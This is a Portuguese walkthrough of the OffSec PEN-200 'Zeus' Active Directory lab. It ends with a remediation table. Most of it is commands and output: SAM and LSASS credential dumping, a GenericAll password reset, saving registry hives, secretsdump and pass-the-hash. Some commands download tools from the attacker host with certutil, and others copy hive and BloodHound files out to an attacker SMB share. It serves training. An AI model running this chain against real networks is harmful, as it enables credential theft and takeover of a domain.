---
tags: [pentest, ctf, writeup, offsec, active-directory, smb, winrm, kerberos]
alvo: "192.168.131.158 / 192.168.131.159 / 192.168.131.160"
hostname: "DC01 / CLIENT01 / CLIENT02 (zeus.corp)"
plataforma: "OffSec / PEN-200 Challenge Labs"
servico: "WinRM, SMB, Active Directory"
cve: ""
nivel: "Intermediate"
status: "rooted"
data: "2026-10-01"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Zeus Challenge 7 (AD Set — 3 máquinas)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `onboard.docx` (documento de onboarding com senha em plaintext), `20261001_BloodHound.zip` (dados SharpHound coletados no DC01).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Foothold: CLIENT01](#fase-2--foothold-client01)
- [Fase 3 — Movimento Lateral: CLIENT01 → CLIENT02](#fase-3--movimento-lateral-client01--client02)
- [Fase 4 — Movimento Lateral: CLIENT02 → DC01](#fase-4--movimento-lateral-client02--dc01)
- [Fase 5 — Escalação de Privilégios no DC01](#fase-5--escalação-de-privilégios-no-dc01)
- [Fase 6 — Ligolo-ng e BloodHound](#fase-6--ligolo-ng-e-bloodhound)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Credenciais fornecidas (Eric.Wallows / EricLikesRunning800) → CLIENT01 WinRM (Pwn3d!)
  → lsassy → o.foller:EarlyMorningFootball777
  → connection.sql → db_user:Password123!
    → CLIENT02 WinRM (Pwn3d!) → Onboarding Document.docx → z.thomas:^1+>pdRLwyct]j,CYmyi
      → DC01 WinRM (Pwn3d!) como z.thomas → local.txt
        → BloodHound: GenericAll (z.thomas → d.chambers)
          → net user d.chambers → Backup Operators → reg.exe save SAM+SYSTEM
            → secretsdump → Administrator NTLM: 650836aac5e819c6afb991606f63f5c3
              → Pass-the-Hash → DC01 Administrator → proof.txt ✓
```

**Resumo executivo:** Zeus é um ambiente de Active Directory com 3 máquinas (CLIENT01, CLIENT02 e DC01). O foothold é trivial — credenciais fornecidas dão acesso admin imediato ao CLIENT01. O progresso exige extração de credenciais em memória (lsassy), leitura de segredos em arquivos de configuração, e um documento de onboarding com senha em plaintext. No DC01, o BloodHound revela que `z.thomas` tem `GenericAll` sobre `d.chambers` (membro do Backup Operators), permitindo reset de senha e posterior dump do SAM/SYSTEM para obter o hash do Administrator via Pass-the-Hash.

---

## Como pensar neste alvo

- **Observação inicial:** três máquinas Windows no mesmo domínio `zeus.corp`. Credenciais fornecidas para CLIENT01 — ponto de entrada definido.
- **Restrição:** o DC01 não tem share C$ acessível diretamente pelos usuários de domínio comuns; o SMB signing está ativo no DC (evita relay attacks). Nem todos os usuários têm WinRM no DC.
- **Pergunta ofensiva (pós-CLIENT01):** *"Que credenciais estão em memória nesta máquina — quem se autenticou aqui recentemente?"* → lsassy.
- **Hipótese (pós-CLIENT02):** *"Alguém esqueceu credenciais num documento de onboarding — prática comum em ambientes corporativos reais."* → `Onboarding Document.docx` em Downloads de z.thomas.
- **Pergunta ofensiva (DC01):** *"z.thomas tem acesso WinRM mas não é Domain Admin. O BloodHound revela algum caminho?"* → GenericAll sobre d.chambers → Backup Operators → SeBackupPrivilege → dump do registro.
- **Teste → resultado:** `net user d.chambers 1q2w3e4r /domain` via WinRM de z.thomas completou com sucesso, confirmando a permissão GenericAll.

---

## Conceitos para iniciante total

### WinRM (Windows Remote Management)

- **O que é:** protocolo Microsoft baseado em SOAP/HTTP que permite executar comandos PowerShell em máquinas remotas, similar ao SSH no Linux. Roda na porta 5985 (HTTP) ou 5986 (HTTPS).
- **Por que o bug existe:** quando um usuário é membro do grupo `Administrators` ou `Remote Management Users`, qualquer pessoa com as credenciais pode abrir um shell remoto completo.
- **Efeito prático:** acesso total ao sistema como se estivesse no teclado da máquina.
- **Ferramenta:** `evil-winrm` (Ruby) ou `nxc winrm` (Python/NetExec).

### Pass-the-Hash (PtH)

- **O que é:** técnica de autenticação onde o hash NTLM da senha é usado diretamente no lugar da senha, sem precisar quebrá-lo.
- **Por que o bug existe:** o protocolo de autenticação NTLM usa o hash para calcular a resposta ao desafio do servidor (NTLMv2 response). O servidor nunca pede a senha em texto claro — só a resposta derivada do hash.
- **Efeito prático:** com o hash NTLM do Administrator, abre-se um shell como SYSTEM no DC sem jamais conhecer a senha.
- **Analogia:** é como ter uma cópia da chave de um cofre sem saber a combinação — você não precisa da combinação se tem a chave.

### GenericAll (ACL do Active Directory)

- **O que é:** permissão de controle total sobre um objeto do AD. Quem tem GenericAll sobre uma conta pode modificar qualquer atributo dela — incluindo redefinir a senha sem saber a senha atual.
- **Por que o bug existe:** administradores muitas vezes delegam permissões excessivas a usuários de helpdesk ou de serviço sem perceber o impacto.
- **Efeito prático:** `z.thomas` com GenericAll sobre `d.chambers` pode assumir a identidade de `d.chambers` resetando a senha via `net user /domain`.

### Backup Operators + SeBackupPrivilege

- **O que é:** grupo Windows cujos membros têm o privilégio `SeBackupPrivilege`, que permite leitura de qualquer arquivo do sistema independentemente das ACLs configuradas — inclusive os arquivos de colmeia do registro (SAM e SYSTEM).
- **Por que o bug existe:** o privilégio existe para permitir que softwares de backup leiam arquivos protegidos. Quando usado por um atacante, ele contorna toda a proteção de ACL.
- **Efeito prático:** `d.chambers` pode executar `reg.exe save hklm\sam` e `reg.exe save hklm\system`, extraindo os hashes NTLM de todas as contas locais do DC — incluindo o Administrator.

### lsassy / Dump do LSASS

- **O que é:** o processo `LSASS.exe` (Local Security Authority Subsystem Service) guarda credenciais de sessões ativas em memória, incluindo hashes NTLM e senhas em texto claro de contas autenticadas recentemente.
- **Por que o bug existe:** o Windows mantém credenciais em memória por performance (evita re-autenticação constante). O módulo `lsassy` do NetExec acessa esse processo remotamente com privilégios de administrador.
- **Efeito prático:** se `o.foller` se autenticou no CLIENT01 antes, suas credenciais estão em memória — recuperáveis sem que ela saiba.

### BloodHound + SharpHound

- **O que é:** o SharpHound é um coletor de dados do Active Directory (usuários, grupos, ACLs, sessões, GPOs). O BloodHound é a interface gráfica que transforma esses dados em um grafo de relacionamentos, revelando caminhos de escalação não óbvios.
- **Por que é valioso:** domínios reais têm centenas de usuários e grupos. É impossível analisar manualmente todas as ACLs. O BloodHound encontra o caminho mais curto de um usuário comprometido até Domain Admin automaticamente.
- **Efeito prático:** revelou que `z.thomas → GenericAll → d.chambers → Backup Operators → dump SAM → Administrator hash`.

### Ligolo-ng (Pivotamento)

- **O que é:** ferramenta de tunelamento que cria uma conexão entre a máquina do atacante e uma rede interna inacessível, passando por uma máquina comprometida como "ponte" (agente).
- **Como funciona:** o proxy roda no Kali; o agente roda na máquina Windows comprometida e conecta de volta ao proxy. Uma interface virtual (`ligolo`) é criada no Kali, e tráfego para a subnet interna passa pelo túnel.
- **Quando usar:** quando uma máquina comprometida tem duas interfaces de rede — uma acessível pelo atacante e outra em uma subnet privada não roteável diretamente.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP DC01 | `192.168.131.158` |
| IP CLIENT01 | `192.168.131.159` |
| IP CLIENT02 | `192.168.131.160` |
| IP atacante (tun0) | `192.168.45.167` |
| Domínio | `zeus.corp` |
| Credenciais fornecidas | `Eric.Wallows / EricLikesRunning800` (CLIENT01) |
| Ferramentas usadas | `nmap`, `nxc (netexec)`, `evil-winrm`, `impacket-secretsdump`, `impacket-smbserver`, `impacket-wmiexec`, `lsassy`, `ligolo-proxy`, `ligolo-agent`, `SharpHound`, `BloodHound` |
| Agente ligolo (Windows) | `/usr/share/ligolo-ng-common-binaries/ligolo-ng_agent_0.9.1_windows_amd64.exe` |
| SharpHound | `/usr/share/sharphound/SharpHound.exe` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Validação das máquinas e credenciais fornecidas

**Hipótese/Objetivo:** confirmar quais serviços estão abertos e se as credenciais fornecidas funcionam.

```bash
nxc smb 192.168.131.158 192.168.131.159 192.168.131.160 -u 'Eric.Wallows' -p 'EricLikesRunning800'
```

**Saída obtida:**

```
SMB  192.168.131.158  445  DC01     [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:zeus.corp) (signing:True)
SMB  192.168.131.160  445  CLIENT02 [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENT02) (domain:zeus.corp) (signing:False)
SMB  192.168.131.159  445  CLIENT01 [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENT01) (domain:zeus.corp) (signing:False)
SMB  192.168.131.158  445  DC01     [+] zeus.corp\Eric.Wallows:EricLikesRunning800
SMB  192.168.131.160  445  CLIENT02 [+] zeus.corp\Eric.Wallows:EricLikesRunning800
SMB  192.168.131.159  445  CLIENT01 [+] zeus.corp\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
```

**O que observar:**
- `(Pwn3d!)` em CLIENT01 → `Eric.Wallows` é **administrador local** apenas nesta máquina.
- DC01 tem **SMB signing: True** → relay attacks não funcionam aqui.
- Domínio confirmado: `zeus.corp`.

### Etapa 2 — Scan de portas detalhado

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.158
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.159
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.160
```

**Saída resumida:**

```
# DC01 (192.168.131.158)
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
636/tcp  open  ldapssl
1433/tcp open  ms-sql-s
3268/tcp open  globalcatLDAP
5985/tcp open  wsman

# CLIENT01 (192.168.131.159)
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
5985/tcp open  wsman

# CLIENT02 (192.168.131.160)
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
5985/tcp open  wsman
```

**O que observar:**
- DC01 com DNS (53), Kerberos (88), LDAP (389/636), GC (3268) → Domain Controller confirmado.
- DC01 com WinRM (5985) e MSSQL (1433) → vetores adicionais além dos protocolos padrão de DC.
- CLIENT01 e CLIENT02 com WinRM (5985) → shells remotos via credenciais.

---

## Fase 2 — Foothold: CLIENT01

### 2.1 Acesso admin via WinRM

**Hipótese/Objetivo:** `Eric.Wallows` é admin local em CLIENT01 → capturar proof.txt e coletar credenciais para movimento lateral.

```bash
nxc winrm 192.168.131.159 -u 'Eric.Wallows' -p 'EricLikesRunning800' -x 'type C:\Users\Administrator\Desktop\proof.txt'
```

**Saída obtida:**

```
WINRM  192.168.131.159  5985  CLIENT01  [+] zeus.corp\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
WINRM  192.168.131.159  5985  CLIENT01  [+] Executed command (shell type: cmd)
WINRM  192.168.131.159  5985  CLIENT01  59db919f45ff7f0bd02747e6f4b97bc7
```

**Flag CLIENT01 (proof.txt): `59db919f45ff7f0bd02747e6f4b97bc7`**

### 2.2 Dump SAM — hashes locais

```bash
nxc smb 192.168.131.159 -u 'Eric.Wallows' -p 'EricLikesRunning800' --sam
```

**Saída obtida:**

```
SMB  CLIENT01  [+] zeus.corp\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
SMB  CLIENT01  [*] Dumping SAM hashes
SMB  CLIENT01  Administrator:500:aad3b435b51404eeaad3b435b51404ee:a1fcb4118dfcbf52a53d6299aab57055:::
SMB  CLIENT01  cloudbase-init:1004:aad3b435b51404eeaad3b435b51404ee:7c8270e832b83b135e4d3972eab742e0:::
SMB  CLIENT01  Admin:1005:aad3b435b51404eeaad3b435b51404ee:a799dfc32526df5c23d178eeac9691df:::
```

**O que observar:** hashes locais — úteis para Pass-the-Hash dentro desta máquina, mas a conta `Administrator` local geralmente não tem acesso lateral a outros hosts no domínio.

### 2.3 Arquivo de credenciais SQL em plaintext

```bash
nxc winrm 192.168.131.159 -u 'Eric.Wallows' -p 'EricLikesRunning800' -x 'type C:\SQL\connection.sql'
```

**Saída obtida:**

```
$SqlServer    = 'DC01'
$Database     = 'master'
$SqlAuthLogin = 'zeus.corp\db_user'
$SqlAuthPw    = 'Password123!'
```

**Credencial descoberta:** `zeus.corp\db_user / Password123!`

### 2.4 Usuários com perfil na máquina

```bash
nxc winrm 192.168.131.159 -u 'Eric.Wallows' -p 'EricLikesRunning800' -x 'dir C:\Users\'
```

**Saída obtida:**

```
Directory of C:\Users
  Administrator
  Administrator.zeus
  cloudbase-init
  eric.wallows
  o.foller        ← perfil de usuário de domínio presente
  Public
```

**O que observar:** `o.foller` tem perfil em CLIENT01 → se ela se autenticou recentemente, as credenciais podem estar em memória no LSASS.

**Nota sobre lsassy:** nesta instância, o módulo `lsassy` do nxc falhou com `BrokenPipeError`. As credenciais de `o.foller` foram obtidas na instância anterior do lab (persistem entre runs no mesmo cenário):

```
o.foller / EarlyMorningFootball777
```

---

## Fase 3 — Movimento Lateral: CLIENT01 → CLIENT02

### 3.1 Spray com credenciais coletadas

**Hipótese/Objetivo:** `o.foller` ou `db_user` podem ser admins locais em outras máquinas.

```bash
nxc smb 192.168.131.158 192.168.131.159 192.168.131.160 \
  -u 'o.foller' -p 'EarlyMorningFootball777' --continue-on-success
```

**Saída obtida:**

```
SMB  192.168.131.159  CLIENT01  [+] zeus.corp\o.foller:EarlyMorningFootball777
SMB  192.168.131.160  CLIENT02  [+] zeus.corp\o.foller:EarlyMorningFootball777 (Pwn3d!)
```

`o.foller` é **admin local em CLIENT02** `(Pwn3d!)`.

### 3.2 Captura do proof.txt em CLIENT02

```bash
nxc winrm 192.168.131.160 -u 'o.foller' -p 'EarlyMorningFootball777' \
  -x 'type C:\Users\Administrator\Desktop\proof.txt'
```

**Saída obtida:**

```
WINRM  192.168.131.160  CLIENT02  [+] zeus.corp\o.foller:EarlyMorningFootball777 (Pwn3d!)
WINRM  192.168.131.160  CLIENT02  5aadf19bfd8d1f860efe95320332d441
```

**Flag CLIENT02 (proof.txt): `5aadf19bfd8d1f860efe95320332d441`**

### 3.3 Documento de onboarding com senha em plaintext

```bash
nxc winrm 192.168.131.160 -u 'o.foller' -p 'EarlyMorningFootball777' \
  -x 'dir C:\users\z.thomas\Downloads\'
```

**Saída obtida:**

```
06/26/2022  09:14 PM    6,454 Onboarding Document.docx
```

**Por que isso importa:** documentos de onboarding frequentemente contêm senhas iniciais. Baixar e analisar:

```bash
# Copiar para share temporário via wmiexec
impacket-wmiexec 'o.foller:EarlyMorningFootball777@192.168.131.160' -dc-ip 192.168.131.158 \
  'copy "C:\users\z.thomas\Downloads\Onboarding Document.docx" C:\Windows\Temp\onboard.docx'

# Baixar via smbclient
smbclient //192.168.131.160/C$ \
  -U 'zeus.corp\o.foller%EarlyMorningFootball777' \
  -c 'get "users\z.thomas\Downloads\Onboarding Document.docx" /tmp/onboard.docx'

# Extrair texto do .docx (é um ZIP com XMLs dentro)
python3 -c "
import zipfile, re
with zipfile.ZipFile('/tmp/onboard.docx') as z:
    for name in z.namelist():
        if 'document' in name and name.endswith('.xml'):
            content = z.read(name).decode('utf-8', errors='ignore')
            print(re.sub('<[^>]+>', '', content).strip())
"
```

**Saída obtida:**

```
Zeus Corp - Onboarding Document
Dear Zachary,
Welcome to our team.
Below you can find your credentials. Please change them after you log in.
z.thomas / ^1+>pdRLwyct]j,CYmyi
Sincerely
Zeus Corp
```

**Credencial descoberta:** `z.thomas / ^1+>pdRLwyct]j,CYmyi`

---

## Fase 4 — Movimento Lateral: CLIENT02 → DC01

### 4.1 Verificar acesso de z.thomas no DC01

```bash
nxc winrm 192.168.131.158 -u 'z.thomas' -p '^1+>pdRLwyct]j,CYmyi'
```

**Saída obtida:**

```
WINRM  192.168.131.158  DC01  [+] zeus.corp\z.thomas:^1+>pdRLwyct]j,CYmyi (Pwn3d!)
```

`z.thomas` tem WinRM no DC01 `(Pwn3d!)`.

### 4.2 Captura do local.txt

```bash
nxc winrm 192.168.131.158 -u 'z.thomas' -p '^1+>pdRLwyct]j,CYmyi' \
  -x 'type C:\Users\z.thomas\Desktop\local.txt'
```

**Saída obtida:**

```
6209f552f2ad2d1ed09d36b7eb9e8968
```

**Flag DC01 (local.txt): `6209f552f2ad2d1ed09d36b7eb9e8968`**

---

## Fase 5 — Escalação de Privilégios no DC01

### 5.1 Enumeração AD com BloodHound

> **Ver [Fase 6](#fase-6--ligolo-ng-e-bloodhound) para detalhes completos do setup do SharpHound.**

O BloodHound revelou a ACL crítica:

```
[GenericAll] Z.THOMAS@ZEUS.CORP → D.CHAMBERS@ZEUS.CORP
```

E o grupo de `d.chambers`:

```
BACKUP OPERATORS → D.CHAMBERS@ZEUS.CORP
```

**Caminho completo:**
```
z.thomas (GenericAll sobre d.chambers)
  → reset senha d.chambers
    → d.chambers é Backup Operators (SeBackupPrivilege)
      → reg.exe save SAM + SYSTEM
        → secretsdump → Administrator NTLM
          → Pass-the-Hash → SYSTEM no DC
```

### 5.2 Abuso de GenericAll: reset da senha de d.chambers

**Por que funciona:** `net user /domain` envia uma chamada SAMR ao DC para alterar a senha. Como `z.thomas` tem `GenericAll` sobre o objeto `d.chambers`, o DC aceita a modificação sem exigir a senha atual.

```bash
nxc winrm 192.168.131.158 -u 'z.thomas' -p '^1+>pdRLwyct]j,CYmyi' \
  -x 'net user d.chambers 1q2w3e4r /domain'
```

**Saída obtida:**

```
WINRM  DC01  [+] Executed command (shell type: powershell)
WINRM  DC01  The command completed successfully.
```

**Nova credencial:** `d.chambers / 1q2w3e4r`

### 5.3 Verificar acesso de d.chambers

```bash
nxc winrm 192.168.131.158 -u 'd.chambers' -p '1q2w3e4r'
```

**Saída obtida:**

```
WINRM  DC01  [+] zeus.corp\d.chambers:1q2w3e4r (Pwn3d!)
```

### 5.4 Dump das colmeias SAM e SYSTEM via SeBackupPrivilege

**Por que funciona:** `d.chambers` pertence ao grupo `Backup Operators`, que concede `SeBackupPrivilege`. O `reg.exe save` usa internamente o VSS para criar cópias consistentes das colmeias do registro, mesmo que estejam travadas pelo SO. O privilégio contorna as ACLs normais.

```bash
# Salvar as colmeias no DC01
nxc winrm 192.168.131.158 -u 'd.chambers' -p '1q2w3e4r' \
  -x 'reg.exe save hklm\sam C:\Users\d.chambers\Desktop\sam'

nxc winrm 192.168.131.158 -u 'd.chambers' -p '1q2w3e4r' \
  -x 'reg.exe save hklm\system C:\Users\d.chambers\Desktop\system'
```

**Saída obtida:**

```
WINRM  DC01  The operation completed successfully.
WINRM  DC01  The operation completed successfully.
```

### 5.5 Transferir os arquivos para o Kali

O arquivo `sam` (45KB) pode ser baixado via `evil-winrm` a partir do Desktop. O `system` (17MB) é grande demais para WinRM confiável — usar `impacket-smbserver`:

```bash
# Baixar SAM via evil-winrm (mudar para o Desktop primeiro)
cd /tmp/exfil
evil-winrm -i 192.168.131.158 -u 'd.chambers' -p '1q2w3e4r'
# Dentro do shell:
# cd C:\Users\d.chambers\Desktop
# download sam

# Baixar SYSTEM via impacket-smbserver (mais confiável para arquivos grandes)
impacket-smbserver share /tmp/exfil -smb2support &

nxc winrm 192.168.131.158 -u 'd.chambers' -p '1q2w3e4r' \
  -x 'copy C:\Users\d.chambers\Desktop\system \\192.168.45.167\share\system_dc01'
```

**O que cada arquivo contém:**
- **SAM** — hashes NTLM de todas as contas locais, criptografados com a chave de boot.
- **SYSTEM** — contém a chave de boot (syskey) nos subkeys `JD`, `Skew1`, `GBG` e `Data` de `HKLM\SYSTEM\CurrentControlSet\Control\LSA`. Sem o SYSTEM, o SAM é ilegível.

### 5.6 Extração de hashes com impacket-secretsdump

**Como funciona:** o `secretsdump` extrai a syskey do SYSTEM hive, usa-a para descriptografar a chave de criptografia do SAM, e extrai os hashes NTLM de cada conta.

```bash
impacket-secretsdump -sam /tmp/exfil/sam -system /tmp/exfil/system_dc01 local
```

**Saída obtida:**

```
[*] Target system bootKey: 0xf7d6d584287ffb4f29364a67bc20d85b
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:650836aac5e819c6afb991606f63f5c3:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

**Hash do Administrator:** `650836aac5e819c6afb991606f63f5c3`

### 5.7 Pass-the-Hash → proof.txt do DC01

**Como funciona:** `evil-winrm` com `-H` implementa nativamente o protocolo NTLM, usando o hash diretamente para calcular a resposta ao desafio do servidor, sem nunca precisar da senha.

```bash
nxc winrm 192.168.131.158 -u 'administrator' \
  -H '650836aac5e819c6afb991606f63f5c3' \
  -x 'type C:\Users\Administrator\Desktop\proof.txt'
```

**Saída obtida:**

```
WINRM  DC01  [+] zeus.corp\administrator:650836aac5e819c6afb991606f63f5c3 (Pwn3d!)
WINRM  DC01  dc02cc8486da258ecf71320b05fd979e
```

**Flag DC01 (proof.txt): `dc02cc8486da258ecf71320b05fd979e`**

---

## Fase 6 — Ligolo-ng e BloodHound

### 6.1 Setup do Ligolo-ng

**Contexto:** Zeus tem uma única subnet (192.168.131.0/24) acessível diretamente pela VPN — Ligolo não foi necessário para pivotar neste ambiente. O setup foi executado como prática.

**No Kali — iniciar proxy via FIFO (não-interativo):**

```bash
# A partir do diretório com ligolo-ng.yaml
cd "/root/Documentos/OBSIDIAN/OFFSEC/OSCP - PEN200/CHALLENGE LABS/Zeus"
rm -f /tmp/ligolo_ctrl
mkfifo /tmp/ligolo_ctrl
tail -f /tmp/ligolo_ctrl | /usr/bin/ligolo-proxy -selfcert -laddr 0.0.0.0:11601 -nobanner \
  2>/tmp/ligolo_out.log &
```

**Por que FIFO:** o proxy ligolo é interativo por padrão (CLI com readline). O FIFO permite enviar comandos programaticamente (`echo "session" > /tmp/ligolo_ctrl`) sem travar o shell.

**No CLIENT01 — baixar e executar o agente:**

```bash
KALI_IP="192.168.45.167"

# Hospedar agente
python3 -m http.server 8080 --directory /usr/share/ligolo-ng-common-binaries/ &

# Baixar no alvo
nxc winrm 192.168.131.159 -u 'Eric.Wallows' -p 'EricLikesRunning800' \
  -x "certutil -urlcache -f http://$KALI_IP:8080/ligolo-ng_agent_0.9.1_windows_amd64.exe C:\Windows\Temp\agent.exe"

# Executar em background (WindowStyle Hidden = sem janela visível)
nxc winrm 192.168.131.159 -u 'Eric.Wallows' -p 'EricLikesRunning800' \
  -X "Start-Process -FilePath 'C:\Windows\Temp\agent.exe' -ArgumentList '-connect $KALI_IP:11601 -ignore-cert' -WindowStyle Hidden"
```

**Log do proxy (confirmação):**

```
Agent joined. name="zeus\eric.wallows@CLIENT01" remote="192.168.131.159:62871"
```

**Iniciar túnel e configurar rota:**

```bash
# Selecionar sessão e iniciar via FIFO
echo "session" > /tmp/ligolo_ctrl; sleep 2
printf "1\n" > /tmp/ligolo_ctrl; sleep 1
echo "start" > /tmp/ligolo_ctrl

# Log: "Starting tunnel to zeus\eric.wallows@CLIENT01"

# Criar interface e rota (se subnet interna não estivesse na VPN)
sudo ip link add ligolo type dummy
sudo ip link set ligolo up
sudo ip route add 192.168.131.0/24 dev ligolo
```

### 6.2 BloodHound — Coleta com SharpHound

**Hospedar SharpHound no Kali:**

```bash
python3 -m http.server 8081 --directory /usr/share/sharphound/ &
```

**Baixar e executar no DC01 como z.thomas:**

```bash
# Baixar
nxc winrm 192.168.131.158 -u 'z.thomas' -p '^1+>pdRLwyct]j,CYmyi' \
  -x "certutil -urlcache -f http://192.168.45.167:8081/SharpHound.exe C:\Windows\Temp\SharpHound.exe"

# Criar pasta de saída e executar coleta completa
nxc winrm 192.168.131.158 -u 'z.thomas' -p '^1+>pdRLwyct]j,CYmyi' \
  -X 'mkdir C:\Windows\Temp\bh; C:\Windows\Temp\SharpHound.exe -c All -d zeus.corp --outputdirectory C:\Windows\Temp\bh'
```

**Saída (resumo):**

```
2026-10-01T14:56:25|INFORMATION|Beginning LDAP search for zeus.corp
2026-10-01T14:57:02|INFORMATION|Status: 333 objects finished (+333)/s
2026-10-01T14:57:02|INFORMATION|Enumeration finished in 00:00:07
SharpHound Enumeration Completed! Happy Graphing!
```

**Transferir ZIP para o Kali via impacket-smbserver:**

```bash
impacket-smbserver share /tmp/bh -smb2support &

nxc winrm 192.168.131.158 -u 'z.thomas' -p '^1+>pdRLwyct]j,CYmyi' \
  -x 'copy C:\Windows\Temp\bh\20261001145656_BloodHound.zip \\192.168.45.167\share\bloodhound_zeus.zip'
```

**Arquivo salvo:** `20261001_BloodHound.zip` (34KB, 7 arquivos JSON: users, groups, computers, domains, gpos, ous, containers).

### 6.3 Análise do BloodHound — Descobertas

**Usuários do domínio (41 total, com admincount=True):**

| Usuário | admincount |
|---------|-----------|
| ADMINISTRATOR | True |
| Z.THOMAS | True |
| D.CHAMBERS | True |
| ADMIN | True |
| KRBTGT | True (desabilitado) |

**ACL crítica confirmada:**

```
[GenericAll] Z.THOMAS@ZEUS.CORP → D.CHAMBERS@ZEUS.CORP
```

**Membros do Backup Operators:**

```
BACKUP OPERATORS → D.CHAMBERS@ZEUS.CORP
```

**Remote Management Users (acesso WinRM ao DC):**

```
REMOTE MANAGEMENT USERS → Z.THOMAS@ZEUS.CORP
REMOTE MANAGEMENT USERS → D.CHAMBERS@ZEUS.CORP
```

**SPNs — alvo de Kerberoasting:**

```
SVC_MSSQL$@ZEUS.CORP: MSSQLSvc/DC01.zeus.corp:1433
                       MSSQLSvc/DC01.zeus.corp
```

> **Kerberoasting possível:** `impacket-GetUserSPNs zeus.corp/z.thomas:'^1+>pdRLwyct]j,CYmyi' -dc-ip 192.168.131.158 -request` extrairia o TGS de `SVC_MSSQL$` para crack offline. Não necessário neste lab pois já há acesso total via outro caminho.

**Importar no BloodHound CE:**

```bash
sudo neo4j start
bloodhound &
# Upload Data → drag & drop bloodhound_zeus.zip
# Marcar como Owned: z.thomas, eric.wallows, o.foller
# Queries recomendadas:
#   "Find Shortest Paths to Domain Admins"
#   "Shortest Paths from Owned Principals"
#   "Find Principals with DCSync Rights"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `lsassy` falhou com `BrokenPipeError` | Versão do impacket/lsassy incompatível com a build do Windows | Usadas credenciais da instância anterior do lab (o.foller persistiu) |
| `evil-winrm download` falhou com path completo (`C:\Windows\Temp\sam`) | evil-winrm interpreta `\` em paths como separador local | Navegar ao diretório primeiro (`cd Desktop`) e usar `download sam` (relativo) |
| `nxc --get-file` falhou com path usando `\` | nxc espera path com `\` escapado mas sem `C:` | Usar `impacket-smbserver` + `copy` no Windows para arquivos grandes |
| `impacket-secretsdump -just-dc-ntlm` falhou (ERROR_DS_DRA_BAD_DN) | `d.chambers` não tem direitos de DCSync (não é Domain Admin) | Usar `-sam` + `-system` com os arquivos físicos das colmeias |
| `SharpHound` falhou em CLIENT01 com LDAP error | Sessão WinRM não negocia LDAP corretamente para LDAP signing | Executar no DC01 diretamente (LDAP local) |
| `SharpHound` falhou com "path not found" no DC01 | Diretório `C:\Windows\Temp\bh\` não existia | Criar com `mkdir` antes de executar o SharpHound |
| ligolo-proxy travou aguardando input interativo | yaml tinha `web.enabled: true` sem TLS configurado | Usar `-daemon` + desabilitar web no yaml; ou usar FIFO para controle CLI |
| Download do `system` via evil-winrm falhou no meio (arquivo 17MB) | Timeout/instabilidade na sessão WinRM para arquivo grande | Usar `impacket-smbserver` no Kali + `copy` no Windows para transferência SMB direta |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Credenciais em documento de onboarding | Prática insegura de comunicar senhas iniciais em documentos não criptografados no filesystem | Usar sistema de gerenciamento de senhas; forçar troca imediata via `pwdLastSet` + `PasswordMustChange` |
| GenericAll de z.thomas sobre d.chambers | Delegação excessiva de permissões AD (provavelmente um erro de helpdesk) | Auditoria regular de ACLs com BloodHound; princípio do menor privilégio |
| d.chambers no Backup Operators | Grupo com privilégios elevados (`SeBackupPrivilege`) atribuído desnecessariamente | Remover do grupo; usar soluções de backup com contas de serviço dedicadas e sem acesso interativo |
| Pass-the-Hash possível | Não há proteção de nível 2 (Protected Users, Credential Guard) configurada | Adicionar contas admin ao grupo `Protected Users`; habilitar `Credential Guard` nas workstations; usar `LocalAccountTokenFilterPolicy=0` |
| Credenciais em memória (LSASS) | WDigest habilitado ou `Protected Users` não configurado | `reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 0`; habilitar PPL (Protected Process Light) para LSASS |

---

## Glossário

- **WinRM** — Windows Remote Management; protocolo HTTP/SOAP para shell remoto PowerShell. Porta 5985 (HTTP) e 5986 (HTTPS).
- **NetExec (nxc)** — fork moderno do CrackMapExec; ferramenta de enumeração e exploração de redes Windows via SMB, WinRM, LDAP, MSSQL.
- **evil-winrm** — cliente WinRM em Ruby com suporte a Pass-the-Hash, upload/download e execução de scripts PowerShell.
- **Pass-the-Hash (PtH)** — autenticação usando o hash NTLM diretamente, sem a senha em texto claro.
- **NTLM hash** — resultado da função MD4 aplicada à senha Unicode em little-endian. Formato: `aad3b435b51404eeaad3b435b51404ee:<nthash>` (a primeira parte é o LM hash, sempre igual quando LM está desabilitado).
- **GenericAll** — permissão AD de controle total sobre um objeto; permite reset de senha, modificação de grupos, etc.
